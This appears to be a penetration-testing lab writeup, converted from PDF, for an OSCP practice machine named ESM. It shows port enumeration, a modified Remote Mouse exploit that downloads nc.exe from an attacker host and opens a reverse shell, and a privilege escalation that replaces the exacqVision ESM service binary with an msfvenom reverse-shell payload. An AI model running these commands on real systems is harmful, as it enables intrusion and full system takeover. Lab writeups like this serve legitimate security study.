# 89   ESM

> Imported from `/tmp/opencode/htb_archives/oscp/OSCP Writeups/89_-_ESM.pdf`
> Category: `misc`

## Page 1

89 ESM Writeup




     ©




                 1 | Page

## Page 2

.89 Machine

Open ports


21 ..... file zilla
80 ....... apache exacq esm
135
139
445
1978 remoutemouse
1979
1980
8090 ....... apache 2.4.43 ... /project/




21: can connect anonymously
There is project.zip you can download

Zip file contains:

.editorconfig


On 8090

With that name of the zip file

192.168.xx.89:8090/project/
Tried to enum
Found a laravel app

Folders:




                                           2 | Page

## Page 3

.env file contains a app key
(Tried msf and decrypting .env or exploiting it with .env key but not work)

Also on

/storage/framwork/sessions/
Found sessions


But that is useless.

We noticed that 1978 port is open. We googled it and we found that port is for remotemouse

https://wintelguy.com/port-search/1978




Or simply

Nmap 192.168.xx.89 -p1978 -nv

the response is SIN 15win nop nop 300




                                                                                         3 | Page

## Page 4

We found the exploit for the remoutemouse

https://www.exploit-db.com/exploits/46697

But it need some modifications to work properly

The modified part by adding one liner powershell reverse_shell

Ref:

https://hackersinterview.com/oscp/reverse-shell-one-liners-oscp-cheatsheet/


                                                                              4 | Page

## Page 5

5 | Page

## Page 6

Add the ip and port

Open terminal

Nc -lnvp 445

Run the exploit




Then you are user.

Alternative: you can also do it with nc.exe

(GOLDEN)

First upload ncat

def PopCalc(ip):
  MoveMouse(-5000,3000,ip)
  MousePress(mouse.leftClick,ip)
  sleep(2)
  SendString('''powershell''',ip)
  sleep(3)
  SendString("\n",ip)
  sleep(5)
  SendString('''Invoke-WebRequest -Uri 'http://192.168.101.13/nc.exe' -OutFile
C:\Users\Public\nc.exe ''',ip)
                                                                          6 | Page

## Page 7

sleep(1)
  SendString("\n",ip)
  sleep(1)
  print("SUCCESS! Process calc.exe has run on target",ip)




Then edit again the exploit with:

def PopCalc(ip):
  MoveMouse(-5000,3000,ip)
  MousePress(mouse.leftClick,ip)
  sleep(1)
  SendString('''cmd.exe''',ip)
  sleep(1)
  SendString("\n",ip)
  sleep(1)
  SendString(“C:\Users\Public\nc.exe 192.168.101.13 1212 -e cmd.exe",ip)
  sleep(1)
  SendString("\n",ip)
  sleep(1)
  print("SUCCESS! Process calc.exe has run on target",ip)



Or




                                                                           7 | Page

## Page 8

Privesc:

Enumerating reveals the vulnerable services




Exacqvision ESM is likely vilnerable

Which is on port 8090

We found the version on login form

exacqVision ESM 5.12.2




                                              8 | Page

## Page 9

We found the privesc exploit




                               9 | Page

## Page 10

1. Generate malicious .exe on attacking machine
  msfvenom -p windows/shell_reverse_tcp LHOST=192.168.0.163 LPORT=443 -f exe >
/var/www/html/enterprisesystemmanager.exe


2. Setup listener and ensure apache is running on attacking machine
   nc -nlvvp 443
   service apache2 start


3. Download malicious .exe on victim machine
 Powershell invoke-WebRequest -Uri 'http://192.168.101.13/enterprisesystemmanager.exe’ -OutFile C:\Users\Public\
enterprisesystemmanager.exe




4. Rename C:\exacqVisionEsm\EnterpriseSystemManager\enterprisesystemmanager.exe
    enterprisesystemmanager.exe > enterprisesystemmanager.bak


5. Copy/Move downloaded enterprisesystemmanager.exe file to
C:\exacqVisionEsm\EnterpriseSystemManager\


6. Restart victim machine
Shutdown /r

and setup a listener `nc -nvlp 80’


7. Reverse Shell on attacking machine opens
             C:\Windows\system32>whoami
             whoami
             nt authority\system




                                                                                                                   10 | Page
